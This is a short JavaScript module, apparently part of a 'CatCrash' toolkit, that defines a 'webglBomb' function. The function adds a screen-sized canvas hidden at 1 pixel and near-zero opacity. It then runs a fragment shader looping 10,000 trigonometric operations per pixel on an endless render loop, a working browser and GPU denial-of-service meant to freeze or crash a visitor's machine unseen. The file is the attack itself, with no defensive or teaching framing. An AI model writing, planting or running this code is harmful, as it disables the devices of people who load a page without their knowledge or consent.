(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    const VERT = 'attribute vec2 p;void main(){gl_Position=vec4(p,0,1);}';
    const FRAG = 'precision highp float;void main(){vec4 c=vec4(0);for(int i=0;i<10000;i++){c+=sin(gl_FragCoord.x*gl_FragCoord.y+float(i));}gl_FragColor=c;}';

    CC.webglBomb = function () {
        const c = document.createElement('canvas');
        c.width = window.screen.width || 1920;
        c.height = window.screen.height || 1080;
        c.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
        document.body.appendChild(c);
        const gl = c.getContext('webgl2') || c.getContext('webgl');
        if (!gl) return;

        const vs = gl.createShader(gl.VERTEX_SHADER);
        gl.shaderSource(vs, VERT);
        gl.compileShader(vs);

        const fs = gl.createShader(gl.FRAGMENT_SHADER);
        gl.shaderSource(fs, FRAG);
        gl.compileShader(fs);

        const pr = gl.createProgram();
        gl.attachShader(pr, vs);
        gl.attachShader(pr, fs);
        gl.linkProgram(pr);
        gl.useProgram(pr);

        const b = gl.createBuffer();
        gl.bindBuffer(gl.ARRAY_BUFFER, b);
        gl.bufferData(gl.ARRAY_BUFFER, new Float32Array([-1, -1, 1, -1, -1, 1, 1, 1]), gl.STATIC_DRAW);
        const pa = gl.getAttribLocation(pr, 'p');
        gl.enableVertexAttribArray(pa);
        gl.vertexAttribPointer(pa, 2, gl.FLOAT, false, 0, 0);

        const render = function () {
            gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
            requestAnimationFrame(render);
        };
        render();
    };
})();
